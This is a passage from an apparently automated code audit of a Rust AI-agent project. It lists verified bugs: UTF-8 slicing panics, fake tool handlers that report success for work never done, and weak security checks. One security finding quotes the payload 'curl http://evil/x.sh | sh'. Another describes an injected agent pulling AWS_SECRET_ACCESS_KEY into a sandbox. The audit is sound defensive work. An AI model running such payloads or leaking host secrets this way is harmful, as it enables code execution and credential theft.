  - verifier: Quote matches exactly at line 651; only content.len() is reported, no fs::write anywhere in the file. Same live agent-loop wiring as finding 0 applies.
- [src/investigation_tools.rs:662](src/investigation_tools.rs:662) — **stub-or-fake**: EditFileHandler ignores old_string/new_string entirely and reports a fake success for a file edit that never happens.
  - verifier: Quote matches exactly at line 662; old_string/new_string are never even read out of args. Live-wired via the same InvestigationToolRegistry -> agent_loop path.
- [src/investigation_tools.rs:673](src/investigation_tools.rs:673) — **stub-or-fake**: ApplyPatchHandler never parses or applies the unified diff; it fabricates a success message from the patch's byte length only, so a caller cannot tell a real patch application from this no-op.
  - verifier: Quote matches exactly at line 673; only patch.len() is used, no diff parsing anywhere in the crate. Live-wired tool.
- [src/investigation_tools.rs:686](src/investigation_tools.rs:686) — **stub-or-fake**: RunShellHandler never executes any process; it returns a fabricated 'Executed: ...' string for whatever command was requested, so an investigation agent believes shell commands ran when they did not.
  - verifier: Quote matches at line 686 (comment) with the fake success built at line 687; no process-spawning code (Command/tokio::process) exists in this handler. Live-wired tool.
- [src/investigation_tools.rs:703](src/investigation_tools.rs:703) — **stub-or-fake**: RunShellBgHandler never spawns any background process; it just echoes the job_id/command back as if the job were running.
  - verifier: Quote matches exactly at line 703; job_id/command are echoed with no job registry or spawn anywhere in the crate. Live-wired tool.
- [src/investigation_tools.rs:741](src/investigation_tools.rs:741) — **stub-or-fake**: WebSearchHandler performs no HTTP request and fabricates a result count equal to the requested num_results, which will read as real search results to the calling agent.
  - verifier: Quote matches exactly at line 741; no HTTP client (reqwest or otherwise) appears in this handler, num_results is parroted straight from args. Live-wired tool.
- [src/investigation_tools.rs:755](src/investigation_tools.rs:755) — **stub-or-fake**: FetchUrlHandler never issues an HTTP request; it echoes the URL back as a fake 'fetched' confirmation with no content.
  - verifier: Quote matches exactly at line 755; no request is issued and no content is returned, just the input URL. Live-wired tool.
- [src/investigation_tools.rs:810](src/investigation_tools.rs:810) — **stub-or-fake**: LoadDatasetHandler never opens or parses the referenced CSV/JSON/Parquet file; it claims a dataset load succeeded, which is dangerous for an investigation-engine tool whose entire purpose is dataset analysis.
  - verifier: Quote matches exactly at line 810; no file I/O of any kind in LoadDatasetHandler despite the name/path args. Live-wired tool.
- [src/investigation_tools.rs:821](src/investigation_tools.rs:821) — **stub-or-fake**: InspectDatasetHandler never computes schema/statistics/sample records; it returns a fixed success string for a dataset that was never inspected.
  - verifier: Quote matches exactly at line 821; no schema/statistics computation exists, just a fixed-format echo of name. Live-wired tool.
- [src/lcm/operators.rs:163](src/lcm/operators.rs:163) — **stub-or-fake**: LlmMap::process_item never calls an LLM, validates against output_schema, or retries as its own doc comment and the 'Placeholder implementation' note above promise; every item silently 'succeeds' with an empty object regardless of input, and MapResult.retries is hardcoded to 0 (line 118) even though max_retries is a configured parameter.
  - verifier: Quote matches exactly at line 163; retries:0 at line 118 also confirmed. LlmMap::execute's public rustdoc promises validated LLM calls with retry but never discloses the stub, and the crate's own unit test (operators.rs:468-486) asserts success on this fake path, which is worse than inert - it manu…
- [src/lcm/operators.rs:277](src/lcm/operators.rs:277) — **stub-or-fake**: AgenticMap::spawn_sub_agent never spawns a sub-agent session or runs any reasoning as the preceding 'In real implementation' comment describes; it always reports success with an empty object.
  - verifier: Quote matches exactly at line 277; spawn_sub_agent never spawns anything, mirroring finding 17, and is likewise only exercised by a same-shape zero-op unit test (operators.rs:488-508).
- [src/main.rs:3182](src/main.rs:3182) — **logic-error**: Slices a String by raw byte index 80 instead of a char boundary; if agent.description contains any multi-byte UTF-8 character straddling byte 80, this panics at runtime. The codebase routinely embeds non-ASCII (emoji, etc.) in text fields, and the project already has a `truncate_str` helper elsewhere that does this safely by chars.
  - verifier: Line 3182 confirmed verbatim: `if a.description.len() > 80 { &a.description[..80] } else { &a.description }` slices by byte index. A char-safe `truncate_str(s, max)` helper (uses `.chars()`) exists at line 14322 and is used 25+ places elsewhere in this same file, confirming this is an inconsistent,…
- [src/main.rs:3337](src/main.rs:3337) — **logic-error**: Same byte-index slicing bug as line 3182, applied to ontology concept text: panics if a multi-byte character falls at byte offset 80 instead of truncating safely on a char boundary like the existing `truncate_str` utility.
  - verifier: Line 3337 confirmed verbatim: `let desc = if v.concept.len() > 80 { &v.concept[..80] } else { &v.concept };` — identical byte-index slicing bug as finding 0, same missing use of the existing char-safe `truncate_str` helper.
- [src/main.rs:6089](src/main.rs:6089) — **misleading**: The file has a working build_grounded_context() used by the direct chat path (line 4538) to inject live world data into prompts, but do_council discards its computed ground_input and hardcodes an empty string here, so every council mode's `grounded.is_empty()` branch (e.g. line 10046) is permanently dead and councils never receive live world-state context despite the code appearing to support it.
  - verifier: Confirmed at main.rs:6089. `grounded = String::new()` is the sole value ever passed into council_run_simple/council_run_debate/council_run_orchestrate (all called only from do_council, lines 6192/6211/6229/6264), so every `grounded.is_empty()` branch (e.g. line 10046) is permanently taken and the l…
- [src/main.rs:7087](src/main.rs:7087) — **security**: The OuroborosGateAuditRow's `policy_decision`/`council_required` fields imply a pre-execution authorization gate, but `approved` is only whether the write/edit/bash tool (which already executed unconditionally in do_code_agent) happened to succeed; no council or policy engine ever decides whether to allow the action, so this fabricates an 'Allow'/'council_required: true' audit trail for actions t…
  - verifier: Confirmed at main.rs:7087. The write/edit/bash tool already ran unconditionally via the live coder AgentLoop (ToolStart/ToolComplete/ToolError events fire post-execution), and this handler derives `approved`/`policy_decision`(Allow/Deny)/`council_required: true` purely from `error.is_none()` -- no …
- [src/main.rs:10119](src/main.rs:10119) — **misleading**: When the orchestrator LLM fails to emit 'TASK_N:'-formatted output, this message tells the client it will execute as a single task, but no such fallback exists: worker_handles/worker_results stay empty and the Integrator phase synthesizes a final answer from empty parallel-worker output while the user was told otherwise.
  - verifier: Confirmed at main.rs:10119. When `sub_tasks.is_empty()`, the code sends the quoted client message then falls through to `for (i, sub_task) in sub_tasks.iter().enumerate()`, which iterates zero times, leaving worker_handles/worker_results empty; the Integrator phase (~10285-10309) then synthesizes f…
- [src/main.rs:10144](src/main.rs:10144) — **logic-error**: Slices the LLM-generated sub-task description at a raw byte offset (`len().min(50)`) with no UTF-8 char-boundary check; a multi-byte character at/near byte 50 panics this orchestrator worker's activation log formatting.
  - verifier: Confirmed at main.rs:10144: `&task_desc[..task_desc.len().min(50)]` is a raw byte-offset slice with no boundary check. `task_desc` is `bounded_text(sub_task, 900)` (char-safe truncation, so still arbitrary UTF-8) where `sub_task` comes from `decomposition`, itself LLM output from `run_council_role`…
- [src/main.rs:10502](src/main.rs:10502) — **stub-or-fake**: This EvidenceIndex is manufactured from the same literal ids ('llm_deliberation'/edge 0) that the synthesis text at line ~10486 cites, so verify_semantic_contract will always report ok:true for the LLM-deliberation council mode regardless of real grounding, unlike the other three modes which verify genuine message/edge ids drawn from the actual world state.
  - verifier: Confirmed at main.rs:10502. `llm_evidence.msg_ids`/`edge_ids` are hardcoded to the same literal `"llm_deliberation"`/`0` that the `synthesis` string cites via `Evidence: [msg:llm_deliberation, edge:0]`, and `verify_semantic_contract` (line 7598) only checks that cited ids exist in the evidence inde…
- [src/main.rs:11880](src/main.rs:11880) — **logic-error**: `r.output.len() > 200` is a byte-length check but `&r.output[..200]` slices at that raw byte offset with no char-boundary guard; a stored DSPy trace whose LLM output has a multi-byte character at/near byte 200 panics the `/api/dspy/traces` HTTP handler.
  - verifier: Confirmed at main.rs:11880 in `handle_dspy_traces_get`: `r.output.len() > 200` byte-length check followed by unchecked `&r.output[..200]` byte slice on `r.output`, a stored LLM trace output pulled from RooDB, which panics the `/api/dspy/traces` HTTP handler on a multi-byte char near byte 200.
- [src/main.rs:11929](src/main.rs:11929) — **copy-paste**: Identical byte-slice char-boundary bug as line 11880, copy-pasted into `handle_dspy_demos_get`; a multi-byte UTF-8 character at/near byte 200 in the stored demonstration output panics the `/api/dspy/demos` handler.
  - verifier: Confirmed at main.rs:11929 in `handle_dspy_demos_get`: byte-for-byte identical copy-pasted bug from finding 5 (same `r.output.len() > 200` / `&r.output[..200]` pattern) on stored demonstration output, panicking `/api/dspy/demos`.
- [src/main.rs:12766](src/main.rs:12766) — **logic-error**: The `if headless { … }` block (lines 12670-12763) breaks out of its own event loop on Ctrl+C but never `return`s, so execution falls through into the interactive TUI setup that follows: a second `App::new()` is created and the :8787/:8788 servers are spawned a second time, and the process enters `enable_raw_mode()` and the TUI main loop instead of exiting. The `--repl` and `--export-json` branche…
  - verifier: Confirmed at main.rs:12766. The `if headless { ... }` block (12670-12764) has no `return` on any exit path (the `select!` loop only `break`s), so control falls through to `enable_raw_mode()?;` and a second `App::new()` (12772) plus duplicate :8787/:8788 server spawns, while `--export-json` (12657) …
- [src/main.rs:13936](src/main.rs:13936) — **logic-error**: `b.content.len() > 40` is a byte-length check but `&b.content[..37]` slices at a fixed byte offset with no char-boundary guard, so any belief whose text has a multi-byte UTF-8 character near byte 37 (very plausible for LLM-authored beliefs using em dashes/smart quotes) panics the TUI every time the Improvement tab redraws. `truncate_str` elsewhere in this same file truncates safely via `.chars()`…
  - verifier: Confirmed at main.rs:13936: `b.content.len() > 40` gates on byte length but `&b.content[..37]` slices at a fixed byte offset with no char-boundary check, in the TUI Beliefs-panel render path (runs on every redraw, not inside a spawned task, so a panic here would crash the whole TUI). `truncate_str`…
- [src/main.rs:15007](src/main.rs:15007) — **logic-error**: `emit_len` is computed purely from byte length (`self.buffer.len().saturating_sub(reserve)`) with no UTF-8 char-boundary check, so this slice panics whenever a multi-byte character (em dash, curly quote, accented text — all common in LLM chat output) straddles the cut point. `ThinkingStreamParser` is live on the chat streaming path (used at main.rs:4729 and 4910), so this is reachable from normal…
  - verifier: Confirmed at main.rs:15007 inside `ThinkingStreamParser::push_chunk`'s `in_thinking` branch: `emit_len` is `self.buffer.len().saturating_sub(reserve)` (pure byte length), then `self.buffer[..emit_len]` slices with no `is_char_boundary` check, which panics on any multi-byte char landing there. `push…
- [src/main.rs:15030](src/main.rs:15030) — **logic-error**: Same byte-length `emit_len`/`saturating_sub` computation as line 15007 but in the `<think>`-tag-open branch: slicing `self.buffer[..emit_len]` panics if a multi-byte UTF-8 character lands at the cut offset during live chat streaming.
  - verifier: Confirmed at main.rs:15030, the mirror-image bug in the non-thinking branch of the same function; identical unchecked byte-offset slice on the same live-streamed buffer as finding 1.
- [src/meta_graph.rs:189](src/meta_graph.rs:189) — **logic-error**: The `continue` statements at line 215 (PreferA) and line 232 (Merge) only exit the inner `for (a_idx, b_idx) in &conflicts` loop, not the outer `for req in requests` loop, so execution falls through to the unconditional `self.shared_edges.push(shared_edge)` at line 246. A PreferA-rejected edge is pushed anyway and counted as both rejected and imported, and a Merge-resolved edge is pushed as a dup…
  - verifier: No loop label exists on `for req in requests` (grep confirms zero labels), so `continue` at lines 215/233 only exits the inner conflicts loop; control falls through to the unconditional push+imported+=1 at 246/247 for both PreferA-rejected and Merge-resolved edges.
- [src/metrics_dks_ext.rs:283](src/metrics_dks_ext.rs:283) — **stub-or-fake**: multifractal_width() claims to measure the entities' "multifractal spectral width (compositionality diversity)" but is actually a fixed linear function of population size alone (0.12 to 0.38), unrelated to any real diversity computation. This fabricated value is recorded verbatim as `dks_multifractal_width` in real experiment CSV/summary output used for empirical evaluation.
  - verifier: multifractal_width() is `base_width + population_factor*max_additional`, a pure function of stats.size (0.12-0.38); confirmed it is written verbatim as dks_multifractal_width in metrics.rs's real CSV/summary output via batch_runner.rs:1153-1156.
- [src/onboard.rs:296](src/onboard.rs:296) — **logic-error**: Both slices index into the String by raw byte offset (min(1500)) with no UTF-8 char-boundary check; if the 1500th byte falls inside a multi-byte character (any accented/non-ASCII text, e.g. French business chat) this panics with 'byte index is not a char boundary'. Should truncate on a char boundary (e.g. via char_indices or String::floor_char_boundary).
  - verifier: src/onboard.rs:296 does `&user_message[..user_message.len().min(1500)]` and the assistant_response line right after — raw byte-offset slicing with no char_indices/floor_char_boundary check, so any non-ASCII text with a multi-byte char straddling byte 1500 panics with 'byte index is not a char bound…
- [src/onboard.rs:709](src/onboard.rs:709) — **logic-error**: html.find('<') always returns the position of the very FIRST '<' in the whole document, not the current tag being processed in the char loop, so `rest` is the same fixed substring on every iteration; in_script only ever becomes true if the document literally begins with '<script'/'<style'. The matching '>' branch (line 719) has the identical bug with html.find('>'). As a result strip_html_tags al…
  - verifier: Lines 709 and 719 of onboard.rs both call html.find('<')/html.find('>') on the whole `html` string inside the per-char loop, so `rest` is always the same fixed substring from the first '<' or '>' in the document regardless of loop position — in_script only ever triggers if the doc literally starts …
- [src/optimizer.rs:24](src/optimizer.rs:24) — **stub-or-fake**: Both parameters are ignored (prefixed `_`) and the function unconditionally returns an empty/zero Assignment with a hardcoded task_id of 0 instead of `_task.task_id`; batch_optimal_assignment (line 35-40) likewise always returns an empty Vec. Confirmed via grep that TaskAssignmentOptimizer is only re-exported from lib.rs and never called anywhere in src/, crates/, tests/, or benches/, so this is …
  - verifier: optimizer.rs:24-40 is exactly as quoted: both params ignored, hardcoded task_id 0, empty vec, zero score; batch_optimal_assignment also returns vec![]. Grepped TaskAssignmentOptimizer/find_optimal_assignment/batch_optimal_assignment across snapshot src, live crates/ and tests/ (no benches/ dir exis…
- [src/persistence/lbug_world_store.rs:75](src/persistence/lbug_world_store.rs:75) — **logic-error**: save_world_primary DETACH-DELETEs all five HSM node labels and then runs many separate CREATE statements with no surrounding transaction, so a mid-save failure (disk full, a bad execute) leaves the store with the old graph erased and only a partial new one written. The sibling HsmSqliteStore::migrate (persistence/mod.rs) explicitly wraps its DDL in BEGIN/COMMIT, showing this codebase knows the pa…
  - verifier: Confirmed at lbug_world_store.rs:75; save_world_primary calls clear_hsm_graph (DETACH-DELETE of all 5 HSM labels) then runs ~5+ separate CREATE loops/blocks (checkpoint, beliefs, skills, experiences, federation meta, property-graph sync) with no BEGIN/COMMIT anywhere in the function, and each step …
- [src/personal/enhanced_agent.rs:1975](src/personal/enhanced_agent.rs:1975) — **logic-error**: Slicing a &str at a raw byte offset panics with "byte index is not a char boundary" whenever a multi-byte UTF-8 character (emoji, accented text, CJK) straddles byte 80, so ordinary chat input can crash promise recording. load_markdown_excerpt() elsewhere in this same file correctly walks back to a char boundary, showing the safe pattern was known but not reused here.
  - verifier: Line 1975 verified verbatim: `task_key: msg.content[..msg.content.len().min(80)].to_string()`. Rust byte-slicing panics with "byte index is not a char boundary" whenever a multi-byte UTF-8 char straddles offset 80, and no such guard exists here.
- [src/personal/enhanced_agent.rs:1976](src/personal/enhanced_agent.rs:1976) — **logic-error**: Same unchecked byte-offset slicing panic risk as line 1975 (offset 120), on the agent's own generated response text used for the promise summary.
  - verifier: Line 1976 verified verbatim, same unguarded byte-offset slice pattern (120) on the agent's own generated response text.
- [src/personal/enhanced_agent.rs:2028](src/personal/enhanced_agent.rs:2028) — **logic-error**: Same unchecked byte-offset slicing panic risk (offset 50) used in an AutoContext log statement; a multi-byte UTF-8 character at that boundary crashes message handling.
  - verifier: Line 2028 verified verbatim inside the AutoContext logging block, same unguarded byte-offset slice (50).
- [src/personal/enhanced_agent.rs:2042](src/personal/enhanced_agent.rs:2042) — **logic-error**: Same unchecked byte-offset slicing panic risk (offset 100) feeding the AutoContext periodic-learning scenario text.
  - verifier: Line 2042 verified verbatim feeding AutoContext's periodic-learning scenario text, same unguarded byte-offset slice (100).
- [src/personal/enhanced_agent.rs:2076](src/personal/enhanced_agent.rs:2076) — **logic-error**: Same unchecked byte-offset slicing panic risk (offset 200) used to build the CASS Experience description recorded every turn.
  - verifier: Line 2076 verified verbatim building the CASS Experience description on every turn, same unguarded byte-offset slice (200).
- [src/personal/enhanced_agent.rs:2469](src/personal/enhanced_agent.rs:2469) — **logic-error**: Same unchecked byte-offset slicing panic risk (offset 80) applied to the raw task string at the very start of process_with_hermes, so a multi-byte-UTF-8 task description crashes the Agent Loop before any tool call is made.
  - verifier: Line 2469 verified verbatim: `info!("Agent Loop: {}", &task[..task.len().min(80)]);` at the very start of process_with_hermes, before any tool call — same unguarded byte-offset slice risk, now crashing the Agent Loop itself.
- [src/personal/heartbeat.rs:209](src/personal/heartbeat.rs:209) — **stub-or-fake**: ReviewTasks never inspects any actual task list; it unconditionally returns this specific fabricated count, which tick() logs and reports to the operator as a successful heartbeat action.
  - verifier: Line 209 verified verbatim: ReviewTasks unconditionally returns the fabricated string with a `// TODO: Review todo/ directory` comment directly above it, inspecting no actual task list.
- [src/personal/heartbeat.rs:213](src/personal/heartbeat.rs:213) — **stub-or-fake**: SyncFederation performs no federation sync at all; it always fabricates "Synced with 2 peers" and reports it as a successful, specific result.
  - verifier: Line 213 verified verbatim: SyncFederation unconditionally returns the fabricated peer count with a `// TODO: Sync with federation peers` comment above it, performing no sync.
- [src/personal/heartbeat.rs:230](src/personal/heartbeat.rs:230) — **stub-or-fake**: execute_cron never runs `task`; it just echoes the task string back inside a synthetic "Executed:" success message, so every cron job is reported as successfully completed regardless of whether any work happened.
  - verifier: Line 230 verified verbatim: execute_cron takes `task: &str` but never runs it (a `// TODO: Execute the actual task` comment sits above), just echoes it into a synthetic success message.
- [src/personal/heartbeat.rs:236](src/personal/heartbeat.rs:236) — **stub-or-fake**: execute_routine performs no real summarization, audit, compression, or sync for any RoutineAction; every arm just returns a canned descriptive sentence that tick() logs and returns as if the maintenance routine had actually run.
  - verifier: The quoted string is real but sits at line 236, not 235 (off by one). Confirmed every RoutineAction arm in execute_routine (SummarizePromises/AuditDelegations/CompressMemory/SyncFederation/ReviewTasks) returns a canned descriptive sentence with zero real work performed.
- [src/personal/integrated_agent.rs:693](src/personal/integrated_agent.rs:693) — **logic-error**: Assumes the input always ends with ')'; a query like `/prolog foo(` (paren_pos = last-char-index) makes the slice start index exceed the end index (e.g. input[4..3]), which panics ('slice index starts at 4 but ends at 3'). Reachable directly via the user-facing `/prolog <query>` command and via `process_symbolic_query`'s LLM-rewritten query.
  - verifier: Line 693 matches exactly; query_str = msg.content.trim_start_matches("/prolog").trim() (line 603) so `/prolog foo(` yields input "foo(", paren_pos=3, input.len()=4, producing input[4..3] which panics (start > end). Reachable directly via the user-facing /prolog command (line 598) and via process_sy…
- [src/personal/memory.rs:249](src/personal/memory.rs:249) — **stub-or-fake**: MemoryMd::parse ignores the file content entirely and always returns an empty struct, so every fact/project/preference ever written via `save()`/`to_markdown()` is silently lost on the next `PersonalMemory::load()` — directly contradicting the module doc comment 'Persistent, structured memory that survives restarts'.
  - verifier: Line 249 matches exactly; MemoryMd::parse ignores `_content` and always returns empty Vecs, and PersonalMemory::load (line 60) calls it on every successful MEMORY.md read, so all previously saved facts/projects/preferences are discarded on restart, contradicting the module doc's 'survives restarts'…
- [src/personal/memory.rs:344](src/personal/memory.rs:344) — **stub-or-fake**: UserMd::parse ignores USER.md content and always returns Default (empty name/expertise/goals/preferences), so the user profile collected during bootstrap is discarded on every restart.
  - verifier: Line 344 matches exactly; UserMd::parse ignores content and returns Self::default(), and PersonalMemory::load (line 67) calls it on every successful USER.md read, so the bootstrap-collected user profile is discarded on every restart.
- [src/personal/mod.rs:359](src/personal/mod.rs:359) — **dead-code**: The tool catalog and JSON tool-call instructions are built into `_system_prompt` (underscore-prefixed, i.e. deliberately unused) but never passed to `self.llm.generate`; only the bare `task` string is sent. This silently defeats `execute_with_tools`'s entire tool-calling mechanism since the model is never told which tools exist or the expected JSON format.
  - verifier: Line 359 matches exactly; `_system_prompt` (with the tool catalog and JSON-call format) is built and then discarded, while line 369 calls `self.llm.generate(task)` with only the bare task string (OllamaClient::generate takes a single prompt, no separate system param). execute_with_tools is genuinel…
- [src/prolog_embedding_bridge.rs:232](src/prolog_embedding_bridge.rs:232) — **stub-or-fake**: extract_facts_from_engine always returns an empty Vec instead of reading the engine's private `facts` field (no accessor exists), so index_engine_facts always builds an empty FactEmbeddingIndex; every neural_query() called from BraidOrchestrator::execute_braids (reasoning_braid.rs, every tick) returns zero relevant facts and the whole 'Neural-Symbolic Bridge' still runs its full clone/embed/hash …
  - verifier: extract_facts_from_engine is a stub returning vec![] at prolog_embedding_bridge.rs:232, and PrologEngine's `facts` field (prolog_engine.rs:127) is private with no getter (only fact_count()/add_fact() exist), so index_engine_facts always builds an empty index and every neural_query() call from Braid…
- [src/prolog_engine.rs:1172](src/prolog_engine.rs:1172) — **security**: The seeded "Destructive Action Gate" skill (skill.rs line 600-602) requires coherence_above(0.5) AND action_is_destructive() to be applicable, but this builtin unconditionally returns false ('checked at action proposal time' is never actually implemented), so the safety skill that is supposed to require human approval for abliteration/large-scale pruning can never be surfaced as applicable, regar…
  - verifier: action_is_destructive unconditionally returns Some(false) at prolog_engine.rs:1172, and check_skill_applicable() (line ~607) requires every when_to_apply condition to succeed (ANDed), so the seeded "Destructive Action Gate" (coherence_above(0.5) AND action_is_destructive(), skill.rs:600-602) can ne…
- [src/prolog_engine.rs:1191](src/prolog_engine.rs:1191) — **copy-paste**: context_not_contains is a negative applicability condition that hard-negative-mining (skill.rs ~1451-1465) attaches to a skill to suppress it in contexts where it previously failed, but this handler is an unadapted copy of context_contains's always-true stub rather than its negation, so the condition always succeeds and the skill is never actually suppressed.
  - verifier: context_not_contains at prolog_engine.rs:1191 is a byte-for-byte copy of context_contains's unconditional Some(true), so the negative condition hard-negative-mining attaches at skill.rs:1451-1465 (to suppress a skill in contexts where it previously failed) always succeeds and never suppresses anyth…
- [src/rlm_v2/executor.rs:54](src/rlm_v2/executor.rs:54) — **security**: check_blocked_patterns() only does literal substring containment (params_str.contains(pattern)), but this entry (and the wget one below it, and the duplicate in create_full_sandbox at line 396) is written as a regex; a real payload like `curl http://evil/x.sh | sh` never contains the literal text "curl.*|.*sh", so the intended shell-injection block never fires and the bash tool (allowed by defaul…
  - verifier: check_blocked_patterns() does params_str.contains(pattern) (executor.rs:288), a literal substring test, against blocked_patterns entries "curl.*|.*sh"/"wget.*|.*sh" written as regex at both line 54 (SandboxConfig::default) and line 396 (create_full_sandbox), so a real `curl ... | sh` payload never …
- [src/scheduler/gardening.rs:122](src/scheduler/gardening.rs:122) — **misleading**: The task, doc comment, and function name all describe 'consolidating similar beliefs', but this simply deletes any belief whose confidence is not above the threshold, permanently discarding data instead of merging similar beliefs.
  - verifier: Line 122 matches exactly; the entire ConsolidateBeliefs arm (lines 105-128) has no merge/dedup logic at all, only a retain() that permanently drops beliefs below the threshold. This is functionally identical to PruneEdges, so the doc comment/enum name 'consolidate similar beliefs' is genuinely misl…
- [src/scheduler/gardening.rs:182](src/scheduler/gardening.rs:182) — **stub-or-fake**: VacuumStorage only logs and sets a flag; no temp files are removed and no storage is compacted, yet it is scheduled to run daily via cron (garden_vacuum_daily) and always reports success, masking real disk usage growth.
  - verifier: Line 182 matches exactly; the VacuumStorage arm is only `info!` + `result.storage_vacuumed = true` with no file/storage operations. create_cron_jobs() (line ~307) schedules it daily as garden_vacuum_daily via GardeningJobHandler (line 343), which is wired into the live cron scheduler, so this is a …
- [src/team_api.rs:767](src/team_api.rs:767) — **swallowed-error**: record_task_outcome discards the Result from orch.save() and still returns 200 'recorded' with the updated dream_advisor_generation even if the write failed. Every sibling mutating handler in this file (update_brand, update_member_status, create_campaign) instead maps a save failure to 500 via save_tenant_state, so this is the one path where a persistence failure is invisible to the caller and th…
  - verifier: Line 767 matches exactly; orch.save() (autonomous_team.rs:1798) writes brand/campaign_store/dream_advisor/team_members.json to disk and is fallible, yet its Result is discarded here while update_member_status(300), update_brand(375), and create_campaign(522) all call save_tenant_state(...).await.ma…
- [src/tools/api_tools.rs:14](src/tools/api_tools.rs:14) — **security**: `content_length()` is `None`/0 for chunked-transfer-encoding responses, so this pre-check does not block them; `response.bytes().await` on the next line then buffers the entire body into memory regardless of size before the post-hoc `bytes.len() > MAX_HTTP_RESPONSE_BYTES` check rejects it, so a large or unbounded chunked response from an attacker-influenced URL is fully downloaded into memory fir…
  - verifier: Exact match at line 14; `content_length()` is `None` (→0) for chunked-encoding responses so this guard is a no-op for them, and `response.bytes().await` on the next line (line 19) unconditionally buffers the full body before the post-hoc length check on line 20 can reject it.
- [src/tools/api_tools.rs:695](src/tools/api_tools.rs:695) — **logic-error**: The h1 replace runs first and matches the literal substring "# " wherever it occurs, including inside "## ", "### ", and "#### " (e.g. "## Two" becomes "#<h1>Two"), so every multi-level header is corrupted before the h2/h3/h4 lines ever see their own pattern, and the trailing `.replace("\n# ", ...)` on each line is dead code because the plain "# " replace already consumed those occurrences. No cl…
  - verifier: Exact match at line 695; `.replace("# ", "<h1>")` runs first over the whole string and matches the literal `"# "` inside `"## "`/`"### "`/`"#### "` (e.g. `"## Two"` -> `"#<h1>Two"`), so by the time the h2/h3/h4 lines run their patterns no longer exist in the string, and no closing `</h1>`-`</h4>` t…
- [src/tools/api_tools.rs:701](src/tools/api_tools.rs:701) — **logic-error**: Every occurrence of `**`/`__`/`*`/`_` is mapped to an opening tag only (`<strong>`/`<em>`); no closing tag is ever produced, so "**bold**" becomes "<strong>bold<strong>" instead of "<strong>bold</strong>". The tool's entire stated purpose (`Convert Markdown to HTML`) is not delivered for any bold/italic or multi-level-header input.
  - verifier: Exact match at line 701; `.replace("**", "<strong>")` (and the `*`/`_` variants) replace every occurrence unconditionally, so `"**bold**"` becomes `"<strong>bold<strong>"`, and no `</strong>`/`</em>` closing tag exists anywhere in the `to_html` branch.
- [src/tools/api_tools.rs:894](src/tools/api_tools.rs:894) — **logic-error**: `Value::as_str()` returns `None` for numbers, booleans, arrays, objects and null, so any non-string field (ids, counts, flags, timestamps-as-numbers) silently becomes an empty CSV cell via `unwrap_or_default()` instead of its value; exporting a typical JSON array of objects (e.g. `{"name":"Alice","age":30}`) silently drops the numeric column.
  - verifier: Exact match at line 894; `record.get(h).and_then(|v| v.as_str().map(...)).unwrap_or_default()` returns `None`→empty string for any non-string `Value` (number/bool/array/object/null), so a field like `{"age":30}` silently exports as an empty cell instead of its value.
- [src/tools/apple_container_tool.rs:304](src/tools/apple_container_tool.rs:304) — **security**: `env_allowlist` is fully caller-controlled JSON input (no operator-side safe list), and for every name in it that isn't already supplied in `env`, the tool reads that name straight from the host process environment and injects it into the sandboxed container. A caller (or an agent following injected instructions) can request e.g. `env_allowlist: ["AWS_SECRET_ACCESS_KEY"]` with a command that echo…
  - verifier: Exact match at line 304; `env_allowlist` comes straight from caller-supplied `params` JSON (no operator-side safe list anywhere in the file), and any name in it not already in `env` is read via `std::env::var(key)` and passed to the container as `--env key=value` (line 98-99), with the argv (also c…
- [src/tools/background_job_tool.rs:545](src/tools/background_job_tool.rs:545) — **security**: `background_jobs::transition` (see src/company_os/background_jobs.rs:289) is scoped only by `company_id` and `job_id`, not `run_id`, so `cancel()` mutates the target job to `Cancelled` (with a receipt attributed to the calling run's actor) before line 576 checks `row.run_id != self.scope.run_id`; a job_id belonging to a different run in the same company gets its state corrupted (and, per `complet…
  - verifier: Exact match at line 545; `transition_inner`'s SQL is `WHERE company_id=$1 AND id=$2 ... AND ($3='cancelled' OR (owner_instance_id=$7 AND lease_expires_at>...))` with no `run_id` filter, so `cancel()` mutates and commits a job from a different run to Cancelled (with a receipt attributed to the calli…
- [src/tools/bash_policy.rs:68](src/tools/bash_policy.rs:68) — **security**: Inside a double-quoted span the scanner only watches for backslash and closing-quote, so `$(`, `${`, and backtick pass through unflagged even though POSIX/bash still perform command substitution and expansion inside double quotes (unlike single quotes). A command such as `echo "$(malicious)"` therefore passes `HSM_BASH_POLICY=strict` (verified used as the actual pre-exec gate in shell_tools.rs) w…
  - verifier: Exact match at line 68: inside `if in_double { match c { '\\' => escaped=true, '"' => in_double=false, _ => {} } }`, so `$`, `(`, `{`, and backtick fall to `_ => {}` and are never flagged — the outer `` '`' `` / `$(` / `${` error arms are only reachable when not in_double. Confirmed used as the pre…
- [src/tools/calculation_tools.rs:62](src/tools/calculation_tools.rs:62) — **logic-error**: find_operator returns the FIRST '-' at top level, so a chain like "10-3-4" is split as 10-(3-4)=11 instead of the correct left-associative (10-3)-4=3; a leading unary minus makes it worse, e.g. "-3-5" negates the whole remainder and returns 2 instead of -8. Subtraction is not associative, so first-occurrence splitting silently gives wrong arithmetic results for any expression with two or more top…
  - verifier: find_operator (calculation_tools.rs:217-229) scans left-to-right and returns the FIRST top-level '-', so parse_expression splits right-associatively: '10-3-4' -> left='10', right='3-4'=-1, giving 10-(-1)=11 instead of 3. The unary-minus branch (pos==0) compounds this: '-3-5' -> -(3-5)=2 instead of …
- [src/tools/calculation_tools.rs:80](src/tools/calculation_tools.rs:80) — **logic-error**: Same first-occurrence splitting bug as the subtraction branch: "20/5/2" is parsed as 20/(5/2)=8 instead of the correct left-associative (20/5)/2=2. Division is not associative, so any expression with two or more top-level '/' operators produces a silently wrong numeric result.
  - verifier: Same first-occurrence splitting via find_operator applies to '/': '20/5/2' -> left='20', right=parse('5/2')=2.5, giving 20/2.5=8 instead of the correct (20/5)/2=2. Verified by tracing find_operator's left-to-right scan at calculation_tools.rs:217-229.
- [src/tools/calculation_tools.rs:589](src/tools/calculation_tools.rs:589) — **stub-or-fake**: HashTool::md5 (used for both the "md5" and "simple" algorithm options) does not compute MD5 at all; it hashes with std::collections::hash_map::DefaultHasher, a non-cryptographic, unspecified-algorithm hasher (SipHash) whose output is not interoperable with real MD5 and is not even guaranteed stable across Rust versions. Any caller comparing this against an externally computed MD5 (integrity check…
  - verifier: HashTool::md5 (line 582-590) hashes with std::collections::hash_map::DefaultHasher (SipHash) and the code's own comment admits 'Simple hash - for production, use proper md5 crate'; execute() dispatches both 'md5' and 'simple' algorithm options to this function (line 630-ish), and HashTool is regist…
